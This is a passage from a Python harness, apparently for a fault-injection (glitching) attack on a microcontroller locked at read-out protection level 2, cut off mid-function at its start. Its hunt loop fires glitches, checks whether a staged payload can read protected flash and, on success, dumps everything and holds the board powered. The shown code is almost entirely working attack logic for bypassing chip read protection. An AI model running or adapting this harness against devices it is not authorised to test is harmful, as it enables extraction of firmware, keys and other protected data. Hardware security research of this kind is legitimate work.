    print(f'[.] THE HUNT: every land through Joe Grand\'s flow with his payload ({len(payload)} B, CRC32 {zlib.crc32(payload):08x}); reads from stage 2 in the'
          f' flash-boot row. Windows {WIN} step {STEP}; REPEAT {"+".join(str(x) for x in REPS)}; at most {MAXLANDS} lands or {HUNT_HOURS:g} h; stop file {STOPF}.'
          f'  {time.strftime("%F %T")}',flush=True)
    r.open()
    ok,att=r.control_clean_boot()
    print(f'[.] CONTROL, power cycle without a glitch: bootloader answers = {"YES" if ok else "no"};  SWD attaches = {"YES" if att else "no"}',flush=True)
    if att: print('[!] SWD attaches without a glitch: not starting from RDP2 - stopping.',flush=True); return
    r.anchor()
    hit=False
    try:
        while r.nlands<MAXLANDS and (time.monotonic()-t0)<HUNT_HOURS*3600 and not os.path.exists(STOPF):
            land=one_land(r,t0)
            if land is None: print('[!] no land within MAXSHOTS - ending the hunt.',flush=True); break
            if not land: continue
            r.nlands+=1
            try: v=test_land(r,payload,land)
            except SystemExit as e: v={'error':str(e)}; print(f'    [!] land test: {e}',flush=True)
            except Exception as e:
                import traceback; traceback.print_exc(); v={'error':type(e).__name__}
            kinds[land['rdp']]=kinds.get(land['rdp'],0)+1
            read=[k for k,x in v.get('reads',{}).items() if x=='READ']
            print(f'    VERDICT: SRAM boot {v.get("stage1")}; two-vector remap {v.get("variant")}; stage 2 in the flash-boot row {v.get("stage2_flash_row")};'
                  f' reads {v.get("reads") or "-"}'+(f'  ERROR {v.get("error")}' if v.get('error') else ''),flush=True)
            rows.append((land['rdp'],land['hsical'],v.get('stage1'),v.get('stage2_flash_row'),dict(v.get('reads',{}))))
            if read:
                hit=True; KEEP[0]=True
                print(f'\n[***] HIT on land {r.nlands}: the CPU READS {read} in the flash-boot row. Taking everything ...',flush=True)
                try: dump_all(r,payload)
                except Exception: import traceback; traceback.print_exc()
                try:
                    with open(HITF,'w') as fh: fh.write(f'{time.strftime("%F %T")} hunt land {r.nlands}: {read}\n{land}\n')
                except Exception: pass
                break
            if r.nlands%5==0:
                s2=sum(1 for x in rows if x[3]); print(f'\n[soak] {r.nlands} lands ({r.nshots} shots); by RDP byte {kinds}; stage 2 started in the flash-boot row on {s2} of them;'
                      f' no read yet; trigger missed {r.nmiss}',flush=True)
        print(f'\n[=] HUNT ENDED: {r.nlands} lands in {(time.monotonic()-t0)/60:.0f} min; by RDP byte {kinds};'
              f' stage 2 in the flash-boot row on {sum(1 for x in rows if x[3])}; reads: {dict((k,sum(1 for x in rows if x[4].get(k)=="READ")) for k,_,_ in READS)}'
              + ('  *** A READ WORKED ***' if hit else '  no read'),flush=True)
        for row in rows: print('    land: '+repr(row),flush=True)
        if hit: r.hold('the CPU reads a non-volatile area from stage 2 in the flash-boot row')
    finally:
        KEEP[0]=hit
        if not hit:
            try: r.boot0(high=True)
            except Exception: pass

HITF=os.environ.get('HIT_FILE','glitch-results/jg3b.hit')

if __name__=='__main__':
    try: os.remove(STOPF)
    except OSError: pass
    try: os.remove(HITF)
    except OSError: pass
    rig=Rig()
    rig.nshots=0; rig.nlands=0
    try:
        if HUNT: hunt(rig)
        else: run(rig)
    except KeyboardInterrupt: print('\n[.] interrupted',flush=True); KEEP[0]=False
    except Exception:
        traceback.print_exc()
        if KEEP[0]: print('[!] stopped by an error while a land was held - keeping it powered for inspection.',flush=True); rig.hold('error')
    finally: rig.close()
